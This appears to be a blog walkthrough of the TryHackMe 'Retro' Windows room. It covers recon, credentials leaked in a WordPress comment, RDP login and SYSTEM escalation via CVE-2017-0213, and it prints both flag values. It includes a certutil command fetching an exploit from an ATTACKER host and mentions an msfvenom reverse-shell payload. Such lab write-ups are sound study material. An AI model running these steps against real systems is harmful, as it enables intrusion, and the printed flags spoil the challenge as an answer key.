---
title: "TryHackMe Retro: WordPress Creds to SYSTEM via CVE-2017-0213"
date: 2026-12-09T14:46:00+05:30
lastmod: 2026-12-09T14:46:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-retro/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - Windows
  - privilege escalation
  - RDP
  - WordPress
  - CVE-2017-0213
  - gobuster
  - Offensive Security

draft: false
description: "TryHackMe Retro walkthrough: find a WordPress blog, loot a leaked comment for RDP creds, then elevate to SYSTEM with CVE-2017-0213 and a double-extension flag."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Retro |![Retro room icon](https://cdn-images.tryhackme.com/room-icons/a222ca9fb08b8bdc9e10a0f6ba41ea99.jpeg)|

Retro is a hard Windows challenge with a single task and three answers: a hidden web directory, `user.txt`, and `root.txt`. The whole thing is a WordPress blog that leaks its own password, an RDP login, and a local privilege escalation. It sits in the same full-box family as [Anonymous](/post/thm-room-anonymous/) (FTP to SUID root on Linux) and [Red](/post/thm-room-red/) (LFI and Hashcat to root), but Retro is pure Windows and the privesc is a classic COM elevation bug.

The room note says there are two distinct paths to root. The one below (CVE-2017-0213) is the lower-trial-and-error path. The second path, CVE-2019-1388, is literally left behind on the box as a breadcrumb, and I will point it out where it shows up.

## Task 1: Pwn

### Recon: one web port and RDP

The box does not answer ping, so the scan runs with `-Pn`. Two ports matter.

```text
  # nmap -Pn -sC -sV --top-ports 50 10.10.10.10
80/tcp   open  http          Microsoft IIS httpd 10.0
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: RETROWEB
|   Product_Version: 10.0.14393
```

IIS on 80, RDP on 3389, and the NTLM info gives the hostname `RETROWEB` and build `10.0.14393` (Windows Server 2016, x64). No SMB (445) and no WinRM (5985), so once credentials turn up, RDP is the only way in. Worth remembering: that build number decides the privesc later.

### The hidden directory

The root of the site is just the default IIS splash page. A content scan with the dirbuster medium list finds the real application.

```text
  # gobuster dir -u http://10.10.10.10/ -w directory-list-2.3-medium.txt
/retro                (Status: 301) [--> http://10.10.10.10/retro/]
```

The hidden directory the website lives on is **/retro**, a WordPress blog called "Retro Fanatics". That answers the first question.

### Looting the password from WordPress

Every post is written by a single author, Wade. WordPress gives up author names freely, but the useful part is the comments. Instead of clicking through the UI, the comments RSS feed dumps everything in one request:

```text
  # curl -s http://10.10.10.10/retro/index.php/comments/feed/
Comment on Ready Player One by Wade
Leaving myself a note here just in case I forget how to spell it: parzival
```

Wade left himself a password reminder in a blog comment. The theme fits (Ready Player One, and `parzival` is the protagonist's avatar), so the guess is `wade:parzival`. These are the looted credentials, redacted nowhere in the room because the whole point is that Wade published them himself.

### Foothold over RDP

With no SMB or WinRM, the credentials go straight into RDP:

```text
  # xfreerdp /v:10.10.10.10 /u:wade /p:parzival /cert:ignore +clipboard
```

The login works and drops onto Wade's desktop, where `user.txt` is sitting in plain view. Opening it gives the second answer:

```text
user.txt
3b99fbdc6d430bfb51c72c651a261927
```

{{< ad >}}

### Sizing up the privilege escalation

Wade is a normal user. His token has nothing interesting, which rules out the usual Potato-style tricks that need `SeImpersonatePrivilege`:

```text
  C:\> whoami /priv
SeChangeNotifyPrivilege          Bypass traverse checking      Enabled
SeIncreaseWorkingSetPrivilege    Increase a process working set Disabled
```

No impersonation, no backup, nothing. So this is a kernel/COM local-exploit box, not a token-abuse box. The build is `10.0.14393` on x64, which is squarely in range for **CVE-2017-0213**, a Windows COM Aggregate Marshaler elevation-of-privilege bug. The precompiled x64 proof-of-concept drops onto the desktop and runs:

```text
  C:\Users\Wade\Desktop> certutil -urlcache -f http://ATTACKER:8000/CVE-2017-0213_x64.exe e.exe
  C:\Users\Wade\Desktop> e.exe
Building Library with path: script:c:\Users\Wade\Desktop\run.sct
Found TLB name at offset 766
...
Result: 80029C4A
```

The exploit builds its COM scriptlet and spawns a new `cmd.exe` running as SYSTEM:

```text
  C:\Windows\system32> whoami
nt authority\system
```

This is where the `root.txt` hint about "a better shell, perhaps one dipped in venom" earns its place. Run the exploit inside the interactive RDP command window and the elevated shell does not always surface cleanly: the PoC blocks the console and the SYSTEM window can get buried. The reliable fallback is to catch a plain reverse shell first (`msfvenom -p windows/x64/shell_reverse_tcp`, the "venom"), get a stable non-GUI session, and launch the exploit from there so the SYSTEM shell lands on your listener. I staged that reverse shell as a backup, but the exploit's SYSTEM window did come up, so I read the flag straight from it.

### The flag that is not where it says it is

The obvious move fails:

```text
  C:\Windows\system32> type C:\Users\Administrator\Desktop\root.txt
The system cannot find the file specified.

  C:\Windows\system32> where /r C:\ root.txt
INFO: Could not find files for the given pattern(s).
```

`root.txt` does not exist anywhere by that name. The trick is a double extension. Listing the Administrator desktop with all attributes shows the real file:

```text
  C:\Windows\system32> dir /a C:\Users\Administrator\Desktop
            282 desktop.ini
             32 root.txt.txt
```

It is `root.txt.txt`, so every search for `root.txt` misses it. Read it with the full name:

```text
  C:\Windows\system32> type C:\Users\Administrator\Desktop\root.txt.txt
7958b569565d7bd88d10c6f22d1c4063
```

That is the third answer, and the room is done.

### The breadcrumb for the second path

While hunting for the flag, the Recycle Bin gives away the other intended route:

```text
  C:\Windows\system32> dir /a /s C:\$Recycle.Bin
     732,344 $R60J98H.exe   (original path: C:\Users\Wade\Desktop\hhupd.exe)
```

A deleted `hhupd.exe` is the Windows Help program used in **CVE-2019-1388**, a UAC privilege escalation that elevates through a certificate dialog's "View Certificate" link. That is "what the user last was trying to find" from the root hint, and it is the alternative path (the one the remixed room, Blaster, is built around). Either CVE gets you to SYSTEM.

## Takeaways

- **No impersonation privilege reframes the whole privesc.** Seeing only `SeChangeNotifyPrivilege` on a modern Windows build is a signal to stop reaching for Potato attacks and start matching the exact build number to a COM or kernel CVE. The `10.0.14393` build pointed straight at CVE-2017-0213.
- **A missing flag is often a hidden one.** `type` and `where` both failed because the file was `root.txt.txt`, not `root.txt`. On Windows, always list a directory with `dir /a` before deciding a file is gone, and check the Recycle Bin, which here even handed over the second exploit path.

Room solved 100%: 1 task, 3 answers.
